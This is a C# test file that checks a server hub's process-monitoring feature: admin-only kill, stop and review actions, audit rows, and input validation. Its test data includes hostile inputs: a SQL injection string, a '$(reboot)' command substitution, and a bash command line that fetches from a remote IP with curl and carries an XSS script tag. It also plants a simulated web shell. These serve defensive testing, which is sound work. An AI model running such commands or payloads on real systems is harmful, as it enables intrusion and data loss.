using Microsoft.AspNetCore.SignalR;
using Microsoft.AspNetCore.SignalR.Client;
using Runova.ServerCore.Contracts;
using Runova.ServerCore.Security;
using static Runova.ServerCore.Tests.ProcessWatch.ProcessFixtures;

namespace Runova.ServerCore.Tests.ProcessWatch;

/// <summary>
/// The process watch through a real hub connection (T038, D022): Admins only, every action audited
/// (refusals as Denied), the pid and container travelling as values, and hostile command lines
/// coming back over the wire exactly as the kernel kept them.
/// </summary>
public sealed class HubProcessWatchTests
{
    private static CancellationToken Cancel => ProcessWatchKit.Cancel;

    public static TheoryData<string, string> BelowAdmin()
    {
        var data = new TheoryData<string, string>();
        foreach (var role in new[] { CoreRoles.Viewer, CoreRoles.Operator })
        {
            foreach (var method in new[]
            {
                nameof(ICoreHub.GetProcessEvidence),
                nameof(ICoreHub.GetContainerProcesses),
                nameof(ICoreHub.KillProcess),
                nameof(ICoreHub.StopProcessContainer),
                nameof(ICoreHub.ReviewProcessEvidence),
            })
            {
                data.Add(role, method);
            }
        }

        return data;
    }

    [Theory]
    [MemberData(nameof(BelowAdmin))]
    public async Task Roles_below_admin_are_refused(string role, string method)
    {
        await using var kit = await ProcessWatchKit.CreateAsync(role);
        var planted = await kit.Processes.PlantWebShellAsync("shop-web-1", Cancel);
        var web = await kit.Processes.IdOfAsync("shop-web-1", Cancel);
        await kit.CheckAsync();
        await using var hub = await kit.ConnectAsync();

        object argument = method switch
        {
            nameof(ICoreHub.GetProcessEvidence) => new ProcessEvidenceQuery(),
            nameof(ICoreHub.GetContainerProcesses) => new ContainerProcessesQuery("shop-web-1"),
            nameof(ICoreHub.KillProcess) => new KillProcessRequest(web, planted[2].Pid, planted[2].StartTicks),
            nameof(ICoreHub.StopProcessContainer) => new StopProcessContainerRequest(web),
            _ => new ReviewProcessEvidenceRequest([1]),
        };
        var refused = await Assert.ThrowsAsync<HubException>(() => hub.InvokeAsync<object>(method, argument, Cancel));

        Assert.Contains("unauthorized", refused.Message, StringComparison.OrdinalIgnoreCase);
        Assert.Empty(kit.Processes.Kills);
        Assert.DoesNotContain("stop shop-web-1", kit.Docker.Changes);
    }

    [Fact]
    public async Task An_admin_kills_a_flagged_process_with_an_audit_row_and_the_evidence_stays()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        var planted = await kit.Processes.PlantWebShellAsync("shop-web-1", Cancel);
        var web = await kit.Processes.IdOfAsync("shop-web-1", Cancel);
        await kit.CheckAsync();
        await using var hub = await kit.ConnectAsync();
        var evidence = (await kit.EvidenceAsync()).Items.Single(i => i.ProcessName == "sh");

        var result = await hub.InvokeAsync<ProcessActionResult>(nameof(ICoreHub.KillProcess), new KillProcessRequest(web, evidence.Pid, evidence.StartTicks, evidence.Id), Cancel);

        Assert.Empty(result.Problems);
        Assert.Equal([(planted[2].Pid, planted[2].StartTicks)], kit.Processes.Kills);
        var audit = Assert.Single(await kit.AuditAsync());
        Assert.Equal(("processes.kill", "success", "process:shop-web-1"), (audit.Action, audit.Result, audit.Target));
        Assert.Contains($"\"pid\":\"{planted[2].Pid}\"", audit.Parameters, StringComparison.Ordinal);
        Assert.Contains("\"evidence\":", audit.Parameters, StringComparison.Ordinal);

        // Killing it does not close the alert: the attacker may have left something behind.
        Assert.Single(await kit.AlertsAsync());
        Assert.False((await kit.OneAsync(evidence.Id)).StillRunning);
    }

    [Fact]
    public async Task A_refused_kill_comes_back_as_a_problem_and_is_audited_as_denied()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        var web = await kit.Processes.IdOfAsync("shop-web-1", Cancel);
        var main = await kit.Processes.MainPidAsync("shop-web-1", Cancel);
        var start = (await kit.Processes.ReadAsync(Cancel)).Processes.Single(p => p.Pid == main).StartTicks;
        await using var hub = await kit.ConnectAsync();

        var result = await hub.InvokeAsync<ProcessActionResult>(nameof(ICoreHub.KillProcess), new KillProcessRequest(web, main, start), Cancel);

        Assert.Equal(["That is the container's main process. Stop the container instead."], result.Problems);
        var audit = Assert.Single(await kit.AuditAsync());
        Assert.Equal(("processes.kill", "denied"), (audit.Action, audit.Result));
        Assert.Empty(kit.Processes.Kills);
    }

    [Theory]
    [InlineData(0, 5L)]
    [InlineData(-4, 5L)]
    [InlineData(10, -1L)]
    public async Task Pids_and_start_times_out_of_range_are_refused_before_anything_runs(int pid, long start)
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        await using var hub = await kit.ConnectAsync();

        await Assert.ThrowsAsync<HubException>(() => hub.InvokeAsync<ProcessActionResult>(nameof(ICoreHub.KillProcess), new KillProcessRequest(null, pid, start), Cancel));

        Assert.Empty(kit.Processes.Kills);
    }

    [Theory]
    [InlineData("shop-web-1")]
    [InlineData("'; DROP TABLE ProcessEvidence; --")]
    [InlineData("$(reboot)")]
    public async Task A_container_that_is_not_a_full_id_is_refused(string container)
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        await using var hub = await kit.ConnectAsync();

        await Assert.ThrowsAsync<HubException>(() => hub.InvokeAsync<ProcessActionResult>(nameof(ICoreHub.StopProcessContainer), new StopProcessContainerRequest(container), Cancel));
        await Assert.ThrowsAsync<HubException>(() => hub.InvokeAsync<ProcessActionResult>(nameof(ICoreHub.KillProcess), new KillProcessRequest(container, 50, 5), Cancel));

        Assert.Empty(kit.Processes.Kills);
        Assert.DoesNotContain(kit.Docker.Changes, change => change.StartsWith("stop", StringComparison.Ordinal));
    }

    [Fact]
    public async Task An_admin_stops_the_container_with_an_audit_row()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        var web = await kit.Processes.IdOfAsync("shop-web-1", Cancel);
        await using var hub = await kit.ConnectAsync();

        var result = await hub.InvokeAsync<ProcessActionResult>(nameof(ICoreHub.StopProcessContainer), new StopProcessContainerRequest(web), Cancel);

        Assert.Empty(result.Problems);
        Assert.Contains("stop shop-web-1", kit.Docker.Changes);
        var audit = Assert.Single(await kit.AuditAsync());
        Assert.Equal(("processes.stop", "success", "process:shop-web-1"), (audit.Action, audit.Result, audit.Target));
    }

    [Fact]
    public async Task An_admin_marks_evidence_reviewed_with_a_note_and_an_audit_row()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        await kit.Processes.PlantWebShellAsync("shop-web-1", Cancel);
        await kit.CheckAsync();
        await using var hub = await kit.ConnectAsync();
        var ids = (await kit.EvidenceAsync()).Items.Select(i => i.Id).ToArray();

        var report = await hub.InvokeAsync<ProcessEvidenceReport>(nameof(ICoreHub.ReviewProcessEvidence), new ReviewProcessEvidenceRequest(ids, "Our deploy script"), Cancel);

        Assert.Equal(0, report.OpenCount);
        Assert.Empty(await kit.AlertsAsync());
        var audit = Assert.Single(await kit.AuditAsync());
        Assert.Equal(("processes.review", "success"), (audit.Action, audit.Result));
        Assert.Contains("Our deploy script", audit.Parameters, StringComparison.Ordinal);
        await Assert.ThrowsAsync<HubException>(() => hub.InvokeAsync<ProcessEvidenceReport>(nameof(ICoreHub.ReviewProcessEvidence), new ReviewProcessEvidenceRequest([]), Cancel));
        await Assert.ThrowsAsync<HubException>(() => hub.InvokeAsync<ProcessEvidenceReport>(nameof(ICoreHub.ReviewProcessEvidence), new ReviewProcessEvidenceRequest(ids, new string('x', 501)), Cancel));
    }

    [Fact]
    public async Task Hostile_command_lines_come_back_over_the_hub_exactly_as_kept()
    {
        await using var kit = await ProcessWatchKit.CreateAsync();
        var web = await kit.Processes.IdOfAsync("shop-web-1", Cancel);
        var main = await kit.Processes.MainPidAsync("shop-web-1", Cancel);
        string[] hostile = ["bash", "-c", "x=\"$(curl -s http://203.0.113.9/a)\"; `whoami`; echo 'it''s'\n\t\u0000\u001b[31m</script><script>alert(1)</script>"];
        kit.Processes.Plant(P(30_000, main, "php-fpm", ["php-fpm: pool www"], "/usr/local/sbin/php-fpm", web, start: 76_000));
        kit.Processes.Plant(P(30_001, 30_000, "bash", hostile, "/usr/bin/bash", web, start: 77_000));
        await kit.CheckAsync();
        await using var hub = await kit.ConnectAsync();

        var list = await hub.InvokeAsync<ProcessEvidenceReport>(nameof(ICoreHub.GetProcessEvidence), new ProcessEvidenceQuery(), Cancel);
        var one = await hub.InvokeAsync<ProcessEvidenceReport>(nameof(ICoreHub.GetProcessEvidence), new ProcessEvidenceQuery(Id: Assert.Single(list.Items).Id), Cancel);
        var tree = await hub.InvokeAsync<ProcessTreeInfo>(nameof(ICoreHub.GetContainerProcesses), new ContainerProcessesQuery(web), Cancel);

        Assert.Equal(hostile, Assert.Single(one.Items).Snapshot!.Nodes.Single(n => n.Pid == 30_001).Argv);
        Assert.Equal(hostile, tree.Nodes.Single(n => n.Pid == 30_001).Argv);
        Assert.Empty(kit.Processes.Kills);
    }
}
